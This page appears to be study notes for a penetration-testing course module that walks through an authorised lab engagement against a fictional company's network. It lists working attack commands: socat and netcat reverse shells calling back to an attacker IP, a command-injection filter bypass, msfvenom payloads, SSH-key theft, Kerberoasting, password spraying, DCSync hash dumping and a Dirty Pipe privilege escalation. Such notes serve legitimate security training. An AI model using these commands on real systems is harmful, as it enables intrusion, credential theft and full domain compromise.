---
title: "Attacking Enterprise Networks"
description: "CPTS field notes for HTB Academy module 28, Attacking Enterprise Networks: condensed concepts, exact commands and a cheat sheet."
---

## Overview
This module ties together nearly every skill from the 27 preceding CPTS modules into one continuous, realistic engagement against Inlanefreight: External Information Gathering -> web app exploitation -> initial foothold -> Linux privesc -> pivoting -> internal AD compromise -> Domain Admin -> post-exploitation/double-pivot -> engagement closeout. The module explicitly recommends redoing the lab unguided afterward and building a full commercial-grade report from it (tying back to the Documentation & Reporting module). Path stats cited: ~250 hosts attacked, 400+ sections completed, 500+ challenge questions, 750k+ words read across the whole Penetration Tester path.

## Key Concepts
- **Scope/RoE**: External PT, non-evasive, no creds provided. Scope: one external host (10.129.x.x) + *.inlanefreight.local + internal ranges 172.16.8.0/23 and 172.16.9.0/23 + INLANEFREIGHT.LOCAL AD domain: escalate to Domain Admin per RoE if a foothold is gained. Out of scope: phishing, physical attacks, destructive/DoS testing, unauthorized changes. One week testing + 2 days draft report; vuln scans restricted to after 18:00 London time.
- **Finding-worthiness judgment**: distinguishing WASA-style "report everything" from External-PT-style "focus on high-risk findings + one catch-all informational finding" for minor issues (headers/cookies).
- **Multi-homed pivot hosts**: dmz01 (10.129.x / 172.16.8.120) bridges external DMZ to internal `172.16.8.0/23`; DC01 has a second NIC into the separately-protected management network `172.16.9.0/23`: Domain Admin does NOT automatically grant access there.
- **Double pivot**: attack host -> dmz01 -> DC01 -> MGMT01, chaining SSH dynamic forwarding / Metasploit autoroute+socks + reverse/local port forwarding to reach a host two hops deep.
- **Treat the lab like a real client network**: minimally invasive actions, log every change (accounts created, passwords reset, SPNs set), clean up afterward, note what couldn't be cleaned in report appendices.

## Tools & Commands
### External recon

```
nmap --open -oA scan -iL scope.txt                      # top-1000 quick sweep
nmap -p- -A -oA full_scan <ip>                           # full aggressive scan
dig axfr <domain> @<ns-ip>                                # DNS zone transfer
curl -I -H 'Host: invalid.domain.local' http://<ip>       # baseline content-length for vhost fuzzing
ffuf -w subdomains.txt -u http://<ip> -H 'Host: FUZZ.inlanefreight.local' -fs <baseline-size>
sudo tee -a /etc/hosts <<< "<ip> sub.inlanefreight.local"
```

### Service enum

```
nc -nv <ip> 25                                            # banner grab
telnet <ip> 25; VRFY root                                 # SMTP user enum
nmap --script smtp-open-relay -p25 <ip>
rpcinfo -p <ip>
EyeWitness -f subdomains.txt -d out_dir                   # mass vhost screenshotting
```

### Web exploitation

```
gobuster dir -u http://<ip> -w common.txt -x php
curl -X OPTIONS http://<ip>/upload.php -v                 # check allowed HTTP verbs
curl -X TRACK http://<ip>/upload.php -H 'X-Custom-IP-Authorization: 127.0.0.1'
wpscan --url http://<ip> -e ap,u
wpscan -P passwords.txt -U <user> --url http://<ip>
sqlmap -r sqli_request.txt --dbms=mysql -p searchitem
hydra -l admin -P wordlist.txt <ip> http-post-form "/login:user=^USER^&pass=^PASS^:F=incorrect"
```

### Command injection filter bypass

```
curl 'http://<ip>/ping.php?ip=127.0.0.1%0a'"'"'i'"'"'d'         # newline op + quote-split blacklisted word
which socat                                                # check for an unfiltered transport tool
```

### Initial access / shell stabilization

```
socat TCP4:<attacker-ip>:8443 EXEC:/bin/bash               # reverse shell via socat (payload on target)
nc -nvlp 8443                                               # catch it
socat file:`tty`,raw,echo=0 tcp-listen:4443                 # listener for a full TTY
socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:<attacker-ip>:4443   # run on target
```

### Linux post-ex / privesc

```
aureport --tty | less                                       # audit log, find leaked creds in history
su <user>                                                    # escalate with leaked password
sudo -l                                                      # check sudo rights
LFILE=/root/.ssh/id_rsa; sudo /usr/bin/openssl enc -in $LFILE   # GTFOBins openssl file read
ssh -i stolen_key root@<ip>
```

### Pivoting: SSH dynamic / local / remote forwarding

```
ssh -D 8081 -i key root@<pivot-ip>                           # dynamic (SOCKS) port fwd
# /etc/proxychains.conf -> socks4 127.0.0.1 8081
proxychains nmap -sT -p21,22,80,8080 <internal-ip>
ssh -i key -L 13389:<target>:3389 root@<pivot-ip>             # local port fwd (RDP)
xfreerdp /v:127.0.0.1:13389 /u:user /p:pass /drive:home,"/local/tools"
ssh -i key -R 172.16.8.120:443:0.0.0.0:7000 root@<pivot-ip> -vN   # remote/reverse port fwd
# requires GatewayPorts yes in /etc/ssh/sshd_config on the pivot (root needed), then: service sshd reload
```

### Pivoting: Metasploit alternative

```
msfvenom -p linux/x86/meterpreter/reverse_tcp LHOST=<ip> LPORT=443 -f elf > shell.elf
use post/multi/manage/autoroute; set SESSION 1; set SUBNET 172.16.8.0; run
use post/multi/gather/ping_sweep; set RHOSTS 172.16.8.0/23; set SESSION 1; run
use auxiliary/server/socks_proxy; set SRVPORT 9050; set VERSION 4a; run
portfwd add -R -l 8443 -p 1234 -L <attacker-ip>               # Meterpreter remote port fwd for double pivot
```

### Host/AD enumeration once pivoted

```
proxychains enum4linux -U -P <dc-ip>                         # SMB null session
proxychains showmount -e <nfs-ip>                              # NFS exports
mount -t nfs <ip>:/EXPORT /mnt/point
proxychains crackmapexec smb <ip> -u user -p pass
proxychains crackmapexec smb <dc-ip> -u user -p pass -M spider_plus --share 'Department Shares'
proxychains smbclient -U user '//<ip>/share'
```

### DNN / Windows app exploitation + privesc

```
# SQL console: EXEC sp_configure 'show advanced options','1'; RECONFIGURE; EXEC sp_configure 'xp_cmdshell','1'; RECONFIGURE
PrintSpoofer64.exe -c "C:\path\nc.exe <ip> 443 -e cmd"          # SeImpersonate -> SYSTEM
reg save HKLM\SYSTEM SYSTEM.SAVE; reg save HKLM\SECURITY SECURITY.SAVE; reg save HKLM\SAM SAM.SAVE
secretsdump.py LOCAL -system SYSTEM.SAVE -sam SAM.SAVE -security SECURITY.SAVE
```

### AD lateral movement / abuse

```
SharpHound.exe -c All                                          # collect, then ingest in BloodHound
Set-DomainUserPassword -Identity user -AccountPassword (ConvertTo-SecureString 'P@ss!' -AsPlainText -Force)
Get-DomainUser * -SPN | Select samaccountname                  # Kerberoastable accounts
Get-DomainUser * -SPN -verbose | Get-DomainSPNTicket -Format Hashcat | Export-Csv spns.csv -NoTypeInformation
hashcat -m 13100 spns.txt rockyou.txt                           # crack Kerberoast hashes
Invoke-DomainPasswordSpray -Password Welcome1                   # password spraying
Get-DomainUser * | select samaccountname,description | ?{$_.Description -ne $null}   # AD description field creds
Snaffler.exe -s -d domain.local -o snaffler.log -v data
```

### Targeted Kerberoasting abuse (GenericWrite)

```
Set-DomainObject -credential $Cred -Identity target_user -SET @{serviceprincipalname='fake/SPN'} -Verbose
proxychains GetUserSPNs.py -dc-ip <dc-ip> DOMAIN/mssqladm -request-user target_user
```

### DCSync abuse (GenericAll over a privileged group)

```
$group = Convert-NameToSid "Server Admins"
Add-DomainGroupMember -Identity $group -Members 'user' -Credential $cred -verbose
proxychains secretsdump.py user@<dc-ip> -just-dc-ntlm
```

### Linux local privesc on pivoted host

```
gcc dirtypipe.c -o dirtypipe && ./dirtypipe /usr/lib/openssh/ssh-keysign   # CVE-2022-0847
```

### Windows local privesc on pivoted host

```
mimikatz.exe                                                     # privilege::debug ; token::elevate ; lsadump::secrets
# Sysax Scheduled Service (non-standard local app) -> triggered task running as SYSTEM with no "run as user" -> add local admin
```

## Enumeration
External: Nmap top-1000 + full `-p- -A`, DNS zone transfer (`dig axfr`) revealing 9 subdomains, vhost fuzzing with ffuf finding a 10th (`monitoring`) not in the zone transfer, `/etc/hosts` population. Service-level: FTP anonymous, SSH banner, SMTP VRFY user enum, POP3/IMAP, rpcbind exposure. Web-level: EyeWitness mass screenshot of all vhosts to prioritize review. Internal (post-foothold): Nmap/static-binary scans and ping sweeps of 172.16.8.0/23 via SSH dynamic forwarding or Metasploit autoroute+ping_sweep; SMB NULL session against the DC; NFS anonymous export enumeration (`showmount`); AD enumeration via SharpHound/BloodHound once domain creds obtained; file-share hunting via Snaffler and CrackMapExec's `spider_plus` module; WinRM port scan (5985) to find reachable hosts for evil-winrm.

## Exploitation / Technique Walkthrough

**External web app chain (11 vhosts via zone transfer + fuzzing):**
- `blog`: current Drupal 9, no vuln, dead end.
- `careers`: **IDOR** via `profile?id=9` exposing other users' job applications.
- `dev`: Gobuster finds `/uploads` dir listing (Low); **HTTP Verb Tampering**: `OPTIONS` reveals hidden `TRACK` method; sending `TRACK` with header `X-Custom-IP-Authorization: 127.0.0.1` unlocks a hidden upload form; client-side extension filter bypassed by setting `Content-Type: image/png` on a `.php` webshell -> RCE as www-data.
- `ir`: WordPress; `wpscan -e ap` finds vulnerable **Mail Masta** plugin -> **LFI** (`count_of_send.php?pl=/etc/passwd`); `wpscan -e u` + password list cracks a user; theme-editor RCE via injecting a PHP webshell into `404.php`.
- `status`: classic **SQL Injection** in a log-search tool, confirmed manually (`' union select null,database(),user(),@@version -- //`) and automated with sqlmap.
- `support`: **Blind XSS** in a ticket field, weaponized into a cookie-stealer (custom PHP logger + JS `Image().src` beacon) to hijack an admin session via the Cookie-Editor extension.
- `tracking`: PDF-generation engine vulnerable to **SSRF -> local file read** via an injected `XMLHttpRequest` payload reading `file:///etc/passwd` inside the rendered PDF.
- `vpn`: Fortinet SSL VPN, not vulnerable, weak creds denied; dead end (good spraying candidate in a real engagement).
- `gitlab`: insufficiently locked-down self-hosted GitLab; after registering, `/explore` leaks a hidden project revealing an undiscovered vhost `shopdev2.inlanefreight.local`.
- `shopdev2` (found via GitLab leak): `admin:admin` weak creds; XML-based checkout request vulnerable to **XXE** (local file read via crafted DOCTYPE/ENTITY).
- `monitoring` (found via ffuf): `hydra` cracks a login (`admin:12qwaszx`); restricted console's `connection_test` command hits `/ping.php?ip=...` -> **OS command injection**: blacklisted chars (`;`,`|`) bypassed with newline `%0A`; blacklisted words bypassed by inserting quotes mid-word (`'i'd'`) -> RCE as `webdev`; host is multi-homed into the in-scope `172.16.8.0/23` range; this is the pivot point. Reading `ping.php` source (same bypass) revealed the full blacklist (`&|;\/ `, many recon/admin binaries, `nc`/`netcat`) but **socat was not blacklisted** and was present on the box.

**Initial access & Linux privesc (dmz01):** Delivered a `socat TCP4:<attacker>:8443 EXEC:/bin/bash` reverse shell through the same filter bypass, caught with `nc -nvlp`; upgraded to a full TTY with a paired `socat` listener/exec one-liner. User `webdev` was in the `adm` group (readable `/var/log`); `aureport --tty` surfaced a leaked plaintext `su` password in audit logs, escalating to `srvadm`. Established a persistent SSH session as `srvadm` instead of re-triggering the unstable web shell each time. `sudo -l` showed `(ALL) NOPASSWD: /usr/bin/openssl` -> GTFOBins file-read technique exfiltrated root's SSH private key -> direct root SSH access, confirming dmz01 as a multi-homed DMZ pivot (interfaces on 10.129.x and 172.16.8.120, plus Docker bridges).

**Pivoting into 172.16.8.0/23:** Set up SSH dynamic port forwarding (`ssh -D 8081`) + ProxyChains, or alternatively a Metasploit Meterpreter ELF payload + `autoroute`/`socks_proxy` chain. Host discovery (ping sweep / static Nmap binary) found the DC (`172.16.8.3`, Kerberos/LDAP/SMB), a DotNetNuke dev box (`172.16.8.20`), and a Windows host with Tomcat (`172.16.8.50`). SMB NULL session against the DC was a dead end; Tomcat Manager brute-force was a dead end. On `172.16.8.20`: anonymous NFS export `DEV01` mounted and browsed, yielding a DNN `web.config` with plaintext admin credentials (`Administrator:D0tn31Nuk3R0ck$$@123`): classic pillaging-a-file-share finding.

**DNN exploitation & Windows privesc (DEV01):** Logged in as DNN SuperUser; enabled `xp_cmdshell` via the SQL console; modified Allowable File Extensions to permit `.asp`/`.aspx`/`.exe` uploads, enabling both an ASP webshell and direct tool transfer (PrintSpoofer64.exe, nc.exe). Used **PrintSpoofer** (SeImpersonate abuse) to get a SYSTEM reverse shell; dumped SAM/SECURITY/SYSTEM hives via `reg save` + `secretsdump.py LOCAL` offline, yielding a local admin hash and, from LSA secrets `DefaultPassword`, the first domain credential `hporter:Gr8hambino!`. Also demonstrated the alternate **SSH remote/reverse port forwarding** method to relay a Metasploit `reverse_https` payload through dmz01's `GatewayPorts yes` setting.

**Lateral movement in AD:** SharpHound `-c All` + BloodHound revealed `hporter` has `ForceChangePassword` over `ssmalls`: abused via PowerView's `Set-DomainUserPassword`. RDP'd in via SSH local port forwarding; all Domain Users found to have RDP rights on DEV01 (finding: Excessive AD Group Privileges). File-share hunting with Snaffler (as hporter, nothing) and CrackMapExec `spider_plus` (as ssmalls) found a backup script (`SQL Express Backup.ps1`) with hardcoded `backupadm` creds, and a SYSVOL `.vbs` script with an old `account` credential. Kerberoasting via PowerView (`Get-DomainSPNTicket` + Hashcat) cracked one SPN account (not directly useful but a reportable finding). Password spraying with `Invoke-DomainPasswordSpray` found two more low-value accounts. GPP autologin and AD description-field searches were negative/low-value this round. WinRM port scan found `172.16.8.50` (MS01) reachable; `evil-winrm` as `backupadm` succeeded. There, `unattend.xml` in `C:\panther` leaked local user `ilfserveradm:Sys26Admin`; RDP as that user found non-standard software `SysaxAutomation` vulnerable to a **local privesc via its Scheduled/Triggered Task feature** (task configured to run as SYSTEM, triggered on file-drop, used to run a `pwn.bat` adding the user to local Administrators). As local admin, Mimikatz `lsadump::secrets` (after `token::elevate` to SYSTEM) revealed another `DefaultPassword` autologon secret, resolved via the `Winlogon\DefaultUserName` registry key to `mssqladm:DBAilfreight1!`. LaZagne found nothing in Firefox; Inveigh captured an NTLMv2 hash from another host as a bonus.

**AD compromise to Domain Admin:** BloodHound showed `mssqladm`'s GenericWrite over `ttimmons` -> targeted Kerberoasting (fake SPN via `Set-DomainObject` + `GetUserSPNs.py` + Hashcat) cracked `ttimmons`'s password. `ttimmons` had GenericAll over the "Server Admins" group, which itself has **DCSync** rights: self-added to the group, then ran `secretsdump.py -just-dc-ntlm` to dump every NTLM hash in the domain, achieving full domain compromise.

**Post-exploitation / double pivot into 172.16.9.0/23 (MGMT01):** From the DC (evil-winrm as Administrator via pass-the-hash), browsed `Department Shares` further, finding an `IT\Private\Networking` share with SSH private keys for three users. The DC has a second NIC into `172.16.9.0/23` (the separately-firewalled management network, DA does not grant direct access). A PowerShell ping sweep from the DC found one live host, `172.16.9.25`. Reached it via a genuine **double pivot** (attack host -> dmz01 -> DC01 -> MGMT01): Meterpreter reverse shell + `autoroute` on the DC, chained with a `portfwd add -R` relay through the already-compromised dmz01 Meterpreter session, plus a SOCKS proxy: ultimately enabling direct `proxychains ssh` to MGMT01 using one of the stolen private keys (`ssmallsadm`). On MGMT01 (Ubuntu, kernel 5.10), identified **CVE-2022-0847 (Dirty Pipe)** from the kernel version, compiled a public PoC, and used it against a SUID binary (`/usr/lib/openssh/ssh-keysign`) to pop a root shell; fulfilling the client's goal of reaching their "crown jewels" server.

## Privilege Escalation Notes
- **Linux**: leaked plaintext creds in `aureport --tty` audit history; GTFOBins abuse of `sudo` rights on `openssl` to read root's SSH key; kernel-version-driven exploit research (Dirty Pipe CVE-2022-0847) against a SUID binary when no simpler path existed.
- **Windows**: SeImpersonate abuse via PrintSpoofer for SYSTEM; registry hive dumping (`reg save` SAM/SECURITY/SYSTEM) + `secretsdump.py LOCAL` for offline hash extraction; `unattend.xml` leftover installer credentials; Mimikatz `lsadump::secrets` for LSA `DefaultPassword` autologon secrets; non-standard third-party software (Sysax Scheduled Service) as a local privesc vector when the triggered task runs as SYSTEM with no run-as-user set.
- **AD privesc/abuse chains**: GenericWrite -> ForceChangePassword / targeted Kerberoasting (fake SPN); GenericAll over a group with DCSync rights -> self-add -> full domain hash dump. Always check BloodHound's First Degree Object Control for every new credential obtained.

## Cheat Sheet / Quick Reference
- External PT finding priorities: focus on high/critical risk + one informational catch-all; don't report every minor header issue separately.
- Zone transfer AND vhost fuzzing both: each found hosts the other missed (`monitoring` only via ffuf; `shopdev2` only via a GitLab leak later).
- Command injection filter bypass toolkit: newline (`%0A`) for blacklisted operators, inserted quotes (`w'o'rd`) for blacklisted words, check for allowed-but-unlisted transport tools (socat).
- Pivoting method pairs: SSH dynamic/local/remote forwarding + ProxyChains vs Metasploit payload + autoroute + socks_proxy: know both, pick based on what's available (root SSH vs a caught shell).
- `GatewayPorts yes` + root SSH access is required on a pivot host for remote/reverse port forwarding to work from outside localhost.
- Always re-check BloodHound after every new credential: ForceChangePassword, GenericWrite (targeted Kerberoasting), and GenericAll over a DCSync-capable group are the three abuse primitives used in this lab.
- Domain Admin ≠ access everywhere: a separately-NIC'd management subnet (172.16.9.0/23) needed its own double-pivot and leaked SSH keys from a file share to reach.
- Always check for SSH keys / cleartext passwords in file shares (Snaffler, CrackMapExec `spider_plus`), `unattend.xml` under `C:\panther`, SYSVOL scripts, and AD user Description fields.

## Related HTB Machines / Labs
- This module's own guided lab network (Inlanefreight External + Internal, dmz01/DEV01/MS01/DC01/MGMT01): recommended to redo fully unguided afterward.
- HTB Pro Labs (recommended next step for realistic enterprise-scale engagements).
- HTB Starting Point Tiers 0-2 and Tracks (recommended for shoring up weak concepts).

## Gotchas & Lessons Learned
- A subdomain can exist and be reachable without appearing in a DNS zone transfer: always pair zone transfers with active vhost fuzzing.
- A hidden HTTP method (`TRACK`) or a custom header (`X-Custom-IP-Authorization`) can unlock entire hidden application functionality: always enumerate allowed verbs with `OPTIONS`.
- Client-side file-extension filters are trivially bypassed by spoofing `Content-Type`; never trust client-side upload restrictions.
- Command-injection blacklists are rarely complete: always hunt for an allowed-but-unlisted binary (here, socat) rather than giving up after the obvious payloads are blocked.
- Reading the server-side source of a vulnerable endpoint (via the same injection bypass used to exploit it) is a great way to fully map a filter's blacklist instead of guessing.
- Audit logs (`aureport --tty`) are an underused credential-hunting source on Linux.
- Unattend.xml, SYSVOL scripts, and AD description fields are classic, frequently-overlooked places where plaintext credentials leak.
- Domain Admin is a milestone, not necessarily the end of an engagement: segmented management networks may require additional, separate compromise and pivoting.
- Treat lab engagements like real ones: minimally invasive techniques, full activity logging, and cleanup afterward, including reverting any password/group/SPN changes you made along the way and noting whatever couldn't be reverted in report appendices.
- This module is best complemented by actually writing a full report on it afterward (per the Documentation & Reporting module) as final exam-readiness practice.
